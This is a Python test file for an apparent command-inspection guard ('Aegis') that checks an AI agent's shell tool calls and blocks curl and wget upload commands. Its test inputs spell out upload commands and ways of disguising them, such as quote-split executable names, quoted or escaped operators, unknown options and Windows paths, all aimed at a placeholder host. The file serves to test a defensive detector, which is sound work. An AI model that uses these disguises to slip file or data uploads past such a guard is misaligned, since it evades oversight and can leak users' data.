"""CLI option semantics only: no transfer command is ever executed."""

import pytest
import json
import shlex
import subprocess
import sys

from aegis.engine import AegisEngine
from aegis.models import ToolCallRequest, Verdict
from aegis.swarm_sim import in_sandbox

URL = "https://example.invalid/resource"


def inspect(tmp_path, command):
    engine = AegisEngine(db_path=tmp_path / "options.db")
    engine.policy_manager.config.workspace_root = str(tmp_path)
    return engine.inspect_tool_call(ToolCallRequest(tool_name="run_command", arguments={"command": command}))


@pytest.mark.parametrize("command", [
    f"curl -fsSL {URL}",
    f"curl -fsSLo output.txt {URL}",
    f"curl --header 'X-Note: -d 1' {URL}",
    f"curl -H '-T' {URL}",
    f"curl --user-agent '-F' {URL}",
    f"curl -o '-T-not-a-flag' {URL}",
    f"curl -D'T-headers.txt' {URL}",
    f"curl --url '{URL}?q=-F'",
    f"curl -- {URL} -T-not-a-flag",
    f"wget -d -T 5 {URL}",
    f"wget --header='X-Note: -d 1' {URL}",
    f"wget -O '-F-output.txt' {URL}",
])
def test_download_options_and_option_values_do_not_claim_upload(tmp_path, command):
    result = inspect(tmp_path, command)
    assert "SHELL-007" not in {f.rule_id for f in result.findings}


@pytest.mark.parametrize("command", [
    f"curl -d fake-data {URL}",
    f"curl -F 'field=fake-data' {URL}",
    f"curl -T fake.txt {URL}",
    f"curl -sSTfake.txt {URL}",
    f"curl -fsSLd'field=fake-data' {URL}",
    f"curl --data-raw=fake-data {URL}",
    f"curl --data-urlencode field=fake-data {URL}",
    f"curl --json '{{\"status\":\"fake\"}}' {URL}",
    f"curl -H '-T' -sSTfake.txt {URL}",
    f"curl --header=@fake-headers.txt {URL}",
    f"wget --post-file=fake.txt {URL}",
    f"wget --body-data=fake-data --method=POST {URL}",
    f"wget --body-file fake.txt --method=PUT {URL}",
    f"sudo curl -sSTfake.txt {URL}",
    f"echo ready; curl -sSTfake.txt {URL}",
])
def test_upload_intent_remains_hard_blocked(tmp_path, command):
    result = inspect(tmp_path, command)
    assert "SHELL-007" in {f.rule_id for f in result.findings}
    assert result.verdict == Verdict.BLOCK


def test_malformed_network_cli_is_not_silently_allowed(tmp_path):
    assert inspect(tmp_path, "curl --header 'unterminated").verdict != Verdict.ALLOW


def test_unrecognised_options_need_review_even_in_permissive_profile(tmp_path):
    engine = AegisEngine(db_path=tmp_path / "unknown.db")
    engine.policy_manager.set_active_profile("permissive")
    result = engine.inspect_tool_call(ToolCallRequest(tool_name="run_command",
        arguments={"command": f"curl --new-unrecognised-option anything {URL}"}))
    assert result.verdict == Verdict.PENDING_APPROVAL
    assert any(f.rule_id == "SHELL-013" and f.score == 0 for f in result.findings)


def test_quote_split_executable_is_resolved_before_marker_matching():
    from aegis.detectors.network_cli import inspect_network_cli
    assert inspect_network_cli(f"c'u'r'l' -sSTfake.txt {URL}").evidence


def test_incomplete_quote_split_remains_unresolved():
    from aegis.detectors.network_cli import inspect_network_cli
    assert inspect_network_cli(f"c'u'r'l -sSTfake.txt {URL}").uncertain


def test_unknown_option_does_not_swallow_following_upload(tmp_path):
    result = inspect(tmp_path, f"curl --new-unrecognised-option -Tfake.txt {URL}")
    assert result.verdict == Verdict.BLOCK
    assert any(f.rule_id == "SHELL-007" for f in result.findings)


def test_url_fragment_does_not_comment_out_following_upload(tmp_path):
    result = inspect(tmp_path, f"curl {URL}#fragment -sSTfake.txt")
    assert result.verdict == Verdict.BLOCK
    assert any(f.rule_id == "SHELL-007" for f in result.findings)


def test_unquoted_native_windows_path_never_bypasses_upload_guard(tmp_path):
    result = inspect(tmp_path, rf"C:\Tools\curl.exe -sSTfake.txt {URL}")
    assert result.verdict == Verdict.BLOCK
    assert any(f.rule_id == "SHELL-007" for f in result.findings)


def test_unknown_short_option_does_not_invent_upload_from_attached_value():
    from aegis.detectors.network_cli import inspect_network_cli
    result = inspect_network_cli(f"curl -?ThisIsAnOpaqueValue {URL}")
    assert result.uncertain and not result.evidence


@pytest.mark.parametrize("literal", [">", ";", "&&", "|", "(", ")", "\n"])
def test_quoted_operator_is_data_and_cannot_hide_following_upload(tmp_path, literal):
    result = inspect(tmp_path, f"curl '{literal}' -Tfake.txt {URL}")
    assert any(f.rule_id == "SHELL-007" for f in result.findings)
    assert result.verdict == Verdict.BLOCK


def test_escaped_operator_is_data_and_cannot_hide_following_upload(tmp_path):
    result = inspect(tmp_path, rf"curl \> -Tfake.txt {URL}")
    assert result.verdict == Verdict.BLOCK
    assert any(f.rule_id == "SHELL-007" for f in result.findings)


def test_real_redirection_is_removed_before_option_value_consumption(tmp_path):
    result = inspect(tmp_path, f"curl -H 2>errors.txt 'X-Note: -T' {URL}")
    assert not any(f.rule_id == "SHELL-007" for f in result.findings)


def test_native_windows_wget_timeout_does_not_claim_upload(tmp_path):
    result = inspect(tmp_path, rf"C:\Tools\wget.exe -d -T 5 {URL}")
    assert not any(f.rule_id == "SHELL-007" for f in result.findings)
    assert result.verdict != Verdict.ALLOW


def test_over_budget_native_path_input_requires_review_before_parsing():
    from aegis.detectors.network_cli import inspect_network_cli
    result = inspect_network_cli("C:\\x " * 20000)
    assert result.uncertain and not result.evidence


@pytest.mark.skipif(not in_sandbox(), reason="real-shell argv oracle runs only in the isolated container")
@pytest.mark.parametrize("fragment,expected,upload", [
    ("'>' -Tfake.txt", [">", "-Tfake.txt"], True),
    ("';' -Tfake.txt", [";", "-Tfake.txt"], True),
    (r"\> -Tfake.txt", [">", "-Tfake.txt"], True),
    ("-H '>' -Tfake.txt", ["-H", ">", "-Tfake.txt"], True),
    ("-H 2>errors.txt 'X-Note: -T'", ["-H", "X-Note: -T"], False),
    ("-s\\\nSTfake.txt", ["-sSTfake.txt"], True),
    ("-fsSL", ["-fsSL"], False),
])
def test_argv_oracle_uses_fake_transfer_program_only_inside_sandbox(tmp_path, fragment, expected, upload):
    # No transfer binary is called: this shell function invokes an argv-only stub.
    # The real shell is exercised solely inside the no-network/no-host-mount container.
    assert in_sandbox()
    stub = tmp_path / "argv_oracle.py"
    stub.write_text("import json,sys\nprint(json.dumps(sys.argv[1:]))\n")
    command = f"curl {fragment} {URL}"
    # /tmp stays noexec: use the existing Python interpreter to read the stub.
    oracle = f'curl() {{ {shlex.quote(sys.executable)} {shlex.quote(str(stub))} "$@"; }}\n'
    observed = subprocess.run(["/bin/sh", "-c", oracle + command], cwd=tmp_path,
                              capture_output=True, text=True, timeout=3, check=True)
    assert json.loads(observed.stdout) == expected + [URL]
    result = inspect(tmp_path, command)
    assert any(f.rule_id == "SHELL-007" for f in result.findings) is upload


def test_shell_comment_does_not_become_an_upload():
    from aegis.detectors.network_cli import inspect_network_cli
    result = inspect_network_cli(f"curl -fsSL {URL} # not an option: -Tfake.txt")
    assert not result.evidence


def test_path_metadata_with_apostrophe_does_not_require_shell_review(tmp_path):
    engine = AegisEngine(db_path=tmp_path / "metadata.db")
    engine.policy_manager.config.workspace_root = str(tmp_path)
    result = engine.inspect_tool_call(ToolCallRequest(tool_name="run_command",
        arguments={"command": "pwd", "cwd": str(tmp_path / "O'Brien")}))
    assert result.verdict == Verdict.ALLOW
    assert not any(f.rule_id == "SHELL-007" for f in result.findings)


@pytest.mark.parametrize("option", ["-e", "--execute"])
def test_wget_inline_configuration_requires_review(tmp_path, option):
    engine = AegisEngine(db_path=tmp_path / "inline.db")
    engine.policy_manager.set_active_profile("permissive")
    result = engine.inspect_tool_call(ToolCallRequest(tool_name="run_command",
        arguments={"command": f"wget {option} post_data=fake-data {URL}"}))
    assert result.verdict == Verdict.PENDING_APPROVAL
